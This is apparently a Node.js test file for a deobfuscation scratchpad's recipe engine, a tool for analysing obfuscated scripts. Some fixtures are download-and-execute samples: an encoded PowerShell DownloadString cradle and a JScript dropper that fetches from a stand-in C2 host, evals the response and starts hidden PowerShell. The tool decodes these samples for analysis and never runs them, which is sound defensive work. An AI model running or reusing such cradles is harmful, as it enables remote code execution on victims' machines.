'use strict';
// scratch-recipe.test.js — the scratchpad's recipe engine
// (src/scratch-recipe.js): steps in order, a hand edit in the middle that
// later steps run on, disabling, reordering, an operation applied to a
// selection in place, a failure that stops the chain, reuse of unchanged
// results, Auto and the hints.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadScratch } = require('../helpers/scratch-modules.js');

const { ScratchOps: O, ScratchRecipe: R } = loadScratch();
const T = (s) => O.text(s);
const out = (res, i) => O.asText(res[i].value);

function recipe(input, steps) {
  const r = R.create(T(input));
  for (const s of steps) R.addStep(r, s.op, s.params || {}, null, { scope: s.scope || null, edit: s.edit || null, enabled: s.enabled !== false });
  return r;
}

test('steps run in order, each on the output of the one before', async () => {
  const b64 = Buffer.from('dlrow olleh').toString('base64');
  const r = recipe(b64, [{ op: 'from-base64' }, { op: 'reverse' }, { op: 'case', params: { to: 'upper' } }]);
  const res = await R.run(r);
  assert.equal(res.map(x => x.status).join(), 'ok,ok,ok');
  assert.equal(out(res, 0), 'dlrow olleh');
  assert.equal(out(res, 1), 'hello world');
  assert.equal(out(res, 2), 'HELLO WORLD');
});

test('a failed step says why and the steps after it wait', async () => {
  const r = recipe('not*base64', [{ op: 'reverse' }, { op: 'from-base64' }, { op: 'case' }, { op: 'reverse' }]);
  const res = await R.run(r);
  assert.equal(res.map(x => x.status).join(), 'ok,error,waiting,waiting');
  assert.match(res[1].error, /Not Base64: "\*"/);
  assert.equal(res[2].waitingFor, 1);
  assert.equal(res[2].value, undefined);
});

test('a step that needs a parameter: an error with `needs`, and the steps after it wait', async () => {
  const r = recipe('abc', [{ op: 'reverse' }, { op: 'xor' }, { op: 'reverse' }, { op: 'case' }]);
  const res = await R.run(r);
  assert.equal(res.map(x => x.status).join(), 'ok,error,waiting,waiting');
  assert.equal(res[1].needs, true);
  assert.equal(res[1].param, 'key');
  assert.equal(res[1].error, 'Needs a key.');
  assert.equal(res[1].value, undefined);
  assert.equal(R.valueAt(r, res, 1), null);
  assert.equal(res[2].waitingFor, 1);
  assert.equal(res[3].waitingFor, 1);
  assert.ok(!('needs' in res[2]) && !('needs' in res[0]));
  // Filled in: it runs, and the flag goes with the error.
  r.steps[1].params.key = '00';
  const res2 = await R.run(r, res);
  assert.equal(res2.map(x => x.status).join(), 'ok,ok,ok,ok');
  assert.ok(!res2[1].needs);
  // A real failure carries no flag.
  r.steps[1].params.key = 'zz';
  const res3 = await R.run(r, res2);
  assert.equal(res3[1].status, 'error');
  assert.ok(!res3[1].needs && !res3[1].param);
  assert.equal(res3[2].status, 'waiting');
  // Empty again: the result of the run before is not reused for it.
  r.steps[1].params.key = '';
  const res4 = await R.run(r, res3);
  assert.equal(res4[1].needs, true);
});

test('only an OpError from need() is a need; any other error with the flag is a failure', async () => {
  const r = recipe('abc', [{ op: 'fixed', params: { text: 'x' } }, { op: 'reverse' }]);
  const def = O.BY_ID.get('fixed');
  const orig = def.run;
  try {
    def.run = () => { const e = new Error('boom'); e.needs = true; e.param = 'key'; throw e; };
    let res = await R.run(r);
    assert.equal(res[0].status, 'error');
    assert.ok(!res[0].needs);
    assert.match(res[0].error, /This step failed: boom/);
    def.run = () => { const e = new O.OpError('odd'); e.needs = 'yes'; throw e; };
    res = await R.run(r);
    assert.ok(!res[0].needs);
    def.run = () => { const e = new O.OpError('Needs x.'); e.needs = true; e.param = { toString: () => 'key' }; throw e; };
    res = await R.run(r);
    assert.equal(res[0].needs, true);
    assert.equal(res[0].param, null);
    // need() inside a step on a selection, and with a hand edit: still a need.
    def.run = orig;
    const r2 = recipe('ab', [{ op: 'xor', scope: { start: 0, end: 1, text: 'a', mode: 'extract' } }]);
    res = await R.run(r2);
    assert.equal(res[0].needs, true);
  } finally {
    def.run = orig;
  }
});

test('a disabled step passes its input on', async () => {
  const r = recipe('abc', [{ op: 'reverse', enabled: false }, { op: 'case', params: { to: 'upper' } }]);
  const res = await R.run(r);
  assert.equal(res[0].status, 'disabled');
  assert.equal(out(res, 1), 'ABC');
});

test('moving a step changes the order; removing it takes it out', async () => {
  const r = recipe('ab', [{ op: 'replace', params: { find: 'a', with: 'x' } }, { op: 'replace', params: { find: 'x', with: 'y' } }]);
  assert.equal(out(await R.run(r), 1), 'yb');
  R.moveStep(r, r.steps[1].id, -1);
  assert.equal(out(await R.run(r), 1), 'xb');
  R.removeStep(r, r.steps[0].id);
  const res = await R.run(r);
  assert.equal(res.length, 1);
  assert.equal(out(res, 0), 'xb');
});

test('unchanged steps are not run again; a change re-runs from that step on', async () => {
  const r = recipe('a,b,c', [{ op: 'split-join', params: { split: ',', join: '' } }, { op: 'case', params: { to: 'upper' } }, { op: 'reverse' }]);
  const first = await R.run(r);
  const again = await R.run(r, first);
  assert.ok(again.every((x, i) => x === first[i]), 'all reused');
  r.steps[1].params.to = 'lower';
  const third = await R.run(r, again);
  assert.equal(third[0], again[0]);
  assert.notEqual(third[1], again[1]);
  assert.equal(out(third, 2), 'cba');
  // A step whose output did not change keeps it, and the steps after it
  // are reused.
  r.steps[0].params.join = '';
  const fourth = await R.run(r, third);
  assert.equal(fourth[2], third[2]);
});

test('firstToRun: the first step whose last result the next run does not keep', async () => {
  const r = recipe('a,b,c', [{ op: 'split-join', params: { split: ',', join: '' } }, { op: 'case', params: { to: 'upper' } }, { op: 'reverse' }]);
  assert.equal(R.firstToRun(r, []), 0, 'no results yet');
  const first = await R.run(r);
  assert.equal(R.firstToRun(r, first), 3, 'nothing changed');
  r.steps[1].params.to = 'lower';
  assert.equal(R.firstToRun(r, first), 1, 'a parameter');
  r.steps[1].params.to = 'upper';
  assert.equal(R.firstToRun(r, first), 3, 'changed back');
  r.steps[2].enabled = false;
  assert.equal(R.firstToRun(r, first), 2, 'turned off');
  r.steps[2].enabled = true;
  r.input = T('a,b,c');
  assert.equal(R.firstToRun(r, first), 0, 'a new input, even with the same text');
  const second = await R.run(r, first);
  assert.equal(R.firstToRun(r, second), 3);
  // A step the run has not reached yet holds the last run's result.
  const part = second.slice();
  part[2] = undefined;
  assert.equal(R.firstToRun(r, part), 2);
  // As the run does: the same answer whatever it keeps.
  r.steps[2].enabled = false;
  const k = R.firstToRun(r, second);
  const third = await R.run(r, second);
  assert.equal(k, 2);
  assert.notEqual(third[2], second[2]);
  assert.ok(third.slice(0, k).every((x, i) => x === second[i]));
});

test('firstToRun after a failure: the steps that wait are kept while they wait for the same step', async () => {
  const r = recipe('abc', [{ op: 'case', params: { to: 'upper' } }, { op: 'xor', params: { key: '' } }, { op: 'reverse' }, { op: 'case', params: { to: 'lower' } }]);
  const first = await R.run(r);
  assert.equal(first[1].needs, true);
  assert.equal(first[2].status, 'waiting');
  assert.equal(R.firstToRun(r, first), 4, 'the need and the waits are its results');
  // A run stopped after the failure, before the waits were written: the
  // steps after it still hold older results, which are not theirs.
  const older = first.slice();
  older[2] = { status: 'ok', value: T('x'), sig: R.sig(r.steps[2]), inRef: T('x') };
  assert.equal(R.firstToRun(r, older), 2);
  r.steps[1].params.key = '41';
  assert.equal(R.firstToRun(r, first), 1, 'the key is filled in');
});

test('a hand edit in the middle: later steps run on the edited text, and it can be undone', async () => {
  const r = recipe('junkaGVsbG8=junk', [{ op: 'reverse', params: { by: 'chars' } }, { op: 'reverse' }, { op: 'from-base64' }]);
  let res = await R.run(r);
  assert.equal(res[2].status, 'error');
  // The analyst deletes the junk from step 2's output, in two edits.
  const st = r.steps[1];
  const before = out(res, 1);
  assert.ok(R.recordEdit(st, before, before.replace(/^junk/, '')));
  res = await R.run(r, res);
  assert.ok(R.recordEdit(st, out(res, 1), out(res, 1).replace(/junk$/, '')));
  res = await R.run(r, res);
  assert.equal(out(res, 1), 'aGVsbG8=');
  assert.equal(out(res, 2), 'hello');
  assert.equal(st.edit.splices.length, 2);
  R.undoEdit(st);
  res = await R.run(r, res);
  assert.equal(out(res, 1), 'aGVsbG8=junk');
  R.undoEdit(st);
  assert.equal(st.edit, null);
});

test('typing on is one splice, so one undo takes it back', async () => {
  const r = recipe('ab', [{ op: 'case' }]);
  let res = await R.run(r);
  const st = r.steps[0];
  let cur = out(res, 0);
  for (const ch of 'xyz') { const next = cur + ch; R.recordEdit(st, cur, next); cur = next; }
  assert.equal(st.edit.splices.length, 1);
  res = await R.run(r, res);
  assert.equal(out(res, 0), 'abxyz');
});

test('a hand edit finds its place again when an earlier step changes, and says so when it cannot', async () => {
  const r = recipe('KEEP x = "evil" KEEP', [{ op: 'replace', params: { find: 'x', with: 'xx' } }, { op: 'case' }]);
  let res = await R.run(r);
  const st = r.steps[1];
  R.recordEdit(st, out(res, 1), out(res, 1).replace('"evil"', '"EVIL"'));
  res = await R.run(r, res);
  assert.equal(out(res, 1), 'keep xx = "EVIL" keep');
  // The first step now adds text before the edit: the edit moves with it.
  r.steps[0].params.with = 'a much longer name';
  res = await R.run(r, res);
  assert.equal(out(res, 1), 'keep a much longer name = "EVIL" keep');
  // The edited text is gone: the step fails and says what is missing.
  r.steps[0].params.find = 'evil';
  r.steps[0].params.with = 'good';
  res = await R.run(r, res);
  assert.equal(res[1].status, 'error');
  assert.match(res[1].error, /hand edit no longer fits: "evil"/);
});

test('an operation applied to a selection replaces it in place', async () => {
  const b64 = Buffer.from('http://x.example.invalid/a').toString('base64');
  const input = '$u = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("' + b64 + '"))';
  const start = input.indexOf(b64);
  const r = recipe(input, [{ op: 'from-base64', scope: { start, end: start + b64.length, text: b64, mode: 'replace' } }]);
  const res = await R.run(r);
  assert.equal(out(res, 0), '$u = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("http://x.example.invalid/a"))');
});

test('a selection finds its text again when it moved, fails when it is gone, and refuses binary in place', async () => {
  const r = recipe('aaa 61626364 zzz', [
    { op: 'replace', params: { find: 'aaa', with: 'a longer prefix' } },
    { op: 'from-hex', scope: { start: 4, end: 12, text: '61626364', mode: 'replace' } },
  ]);
  let res = await R.run(r);
  assert.equal(out(res, 1), 'a longer prefix abcd zzz');
  r.steps[0].params.find = '61626364';
  r.steps[0].params.with = '';
  res = await R.run(r, res);
  assert.match(res[1].error, /selected text \("61626364"\) is no longer in this step's input/);
  const bin = recipe('x 00ff00ff y', [{ op: 'from-hex', scope: { start: 2, end: 10, text: '00ff00ff', mode: 'replace' } }]);
  res = await R.run(bin);
  assert.match(res[0].error, /binary data/);
  bin.steps[0].scope.mode = 'extract';
  res = await R.run(bin);
  assert.equal(Buffer.from(res[0].value.bytes).toString('hex'), '00ff00ff');
});

test('Keep selection only extracts it', async () => {
  const r = recipe('before KEEP after', [{ op: 'keep', scope: { start: 7, end: 11, text: 'KEEP', mode: 'extract' } }]);
  assert.equal(out(await R.run(r), 0), 'KEEP');
});

test('a step over the size limit fails rather than filling memory', async () => {
  const { PARSER_LIMITS } = loadScratch();
  const big = 'a'.repeat(Math.floor(PARSER_LIMITS.SCRATCH_MAX_BYTES / 2) + 10);
  const r = recipe(big, [{ op: 'to-hex' }]);
  const res = await R.run(r);
  assert.equal(res[0].status, 'error');
  assert.match(res[0].error, /over the scratchpad's \d+ MB limit/);
});

test('a run can be cancelled between steps', async () => {
  const r = recipe('abc', [{ op: 'reverse' }, { op: 'reverse' }, { op: 'reverse' }]);
  let n = 0;
  const res = await R.run(r, null, { isCancelled: () => n++ > 0 });
  assert.equal(res, null);
});

test('toJSON / fromJSON keep the steps, not the text', async () => {
  const r = recipe('aGk=', [{ op: 'from-base64' }, { op: 'reverse', enabled: false }]);
  const json = JSON.parse(JSON.stringify(R.toJSON(r)));
  assert.equal(JSON.stringify(json).includes('aGk='), false);
  const r2 = R.fromJSON(T('aGk='), json);
  const res = await R.run(r2);
  assert.equal(out(res, 0), 'hi');
  assert.equal(res[1].status, 'disabled');
});

test('Auto lays an onion down as ordinary steps that reproduce each layer', async () => {
  const inner = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://auto.example.invalid/p.ps1')", 'utf16le').toString('base64');
  const src = '@echo off\r\npowershell.exe -NoP -EncodedCommand ' + inner + '\r\nexit\r\n';
  const a = await R.auto(T(src));
  assert.equal(a.steps.map(s => s.op).join(), 'from-base64,from-utf16');
  assert.equal(a.steps[0].scope.mode, 'extract');
  const r = recipe(src, a.steps);
  const res = await R.run(r);
  assert.equal(out(res, 1), "IEX (New-Object Net.WebClient).DownloadString('http://auto.example.invalid/p.ps1')");
  // The steps are ordinary steps: they can be changed.
  r.steps[1].params.order = 'be';
  assert.notEqual(out(await R.run(r), 1), out(res, 1));
});

test('Auto stops at a script an evaluator resolved, not at the deepest layer under it', async () => {
  // Hex of gzip of a JScript dropper whose URL only the evaluator reads,
  // and which starts a PowerShell command: the deepest layer is that
  // command (`Start-Sleep 1`), the URL is in the JScript layer.
  const js = [
    "var cp = require('child_process');",
    "function k(h) { var o = ''; for (var i = 0; i < h.length; i += 2) o += String.fromCharCode(parseInt(h.substr(i, 2), 16)); return o; }",
    "var u = k('" + Buffer.from('https://c2.example.invalid/next').toString('hex') + "');",
    "require('https').get(u, function (r) { var d = ''; r.on('data', function (x) { d += x; }); r.on('end', function () { eval(d); }); });",
    "cp.exec(k('" + Buffer.from('powershell -nop -w hidden').toString('hex') + "') + ' -c \"Start-Sleep 1\"');",
  ].join('\n');
  const src = require('node:zlib').gzipSync(Buffer.from(js)).toString('hex');
  const a = await R.auto(T(src));
  assert.equal(a.steps.map(s => s.op).join(), 'from-hex,inflate,deob-js', a.message);
  const res = await R.run(recipe(src, a.steps));
  assert.match(out(res, 2), /var u = 'https:\/\/c2\.example\.invalid\/next';/);
  assert.match(a.message, /run Auto again/);
});

test('Auto: spans side by side become one "decode every span in place" step; nothing left says so', async () => {
  const b = (s) => Buffer.from(s).toString('base64');
  const src = 'a = "' + b('http://one.example.invalid/first-stage-payload') + '"\nb = "' + b('http://two.example.invalid/second-stage-payload') + '"\n';
  const a = await R.auto(T(src));
  assert.equal(a.steps.map(s => s.op).join(), 'loupe-inplace');
  assert.match(a.message, /2 encoded or obfuscated spans/);
  const none = await R.auto(T('just some ordinary words here'));
  assert.equal(none.steps.length, 0);
  assert.match(none.message, /nothing more to decode/);
});

test('Auto uses the scanner it is given (the page passes a worker)', async () => {
  let called = 0;
  const a = await R.auto(T('anything'), { scan: async () => { called++; return []; } });
  assert.equal(called, 1);
  assert.equal(a.steps.length, 0);
});

test('hints: what the text or bytes look like, and the step that reads them', () => {
  const ops = (v) => R.hints(v).map(h => h.op);
  assert.ok(ops(T(Buffer.from('IEX whoami; some text', 'utf16le').toString('base64'))).includes('from-ps-encoded'));
  assert.ok(ops(T(require('node:zlib').gzipSync(Buffer.from('x'.repeat(50))).toString('base64'))).includes('ps-compressed'));
  assert.ok(ops(T('48656c6c6f2c20776f726c6421')).includes('from-hex'));
  assert.ok(ops(T('%68%74%74%70%3a')).includes('url-decode'));
  assert.ok(ops(T('x = Chr(104) & Chr(105)')).includes('char-codes'));
  assert.ok(ops(T('p^o^w^e^r^s^h^e^l^l -c')).includes('remove-chars'));
  assert.ok(ops(T("$x = 'llehsrewop'")).includes('reverse'));
  assert.ok(ops(T("$a = 'x' + 'y' + 'z'")).includes('fold-concat'));
  assert.ok(ops(O.bytes(Uint8Array.from(require('node:zlib').gzipSync(Buffer.from('hello'))))).includes('inflate'));
  assert.ok(ops(O.bytes(Uint8Array.from([0x4D, 0x5A, 0x90, 0, 3, 0, 0, 0, 4, 0, 0, 0, 0xFF, 0xFF, 0, 0]))).includes('open'));
  const xored = Uint8Array.from(Buffer.from('this is plain english text that was xored with one byte')).map(c => c ^ 0x37);
  const h = R.hints(O.bytes(xored));
  assert.equal(h[0].op, 'xor');
  assert.equal(h[0].params.key, '37');
});
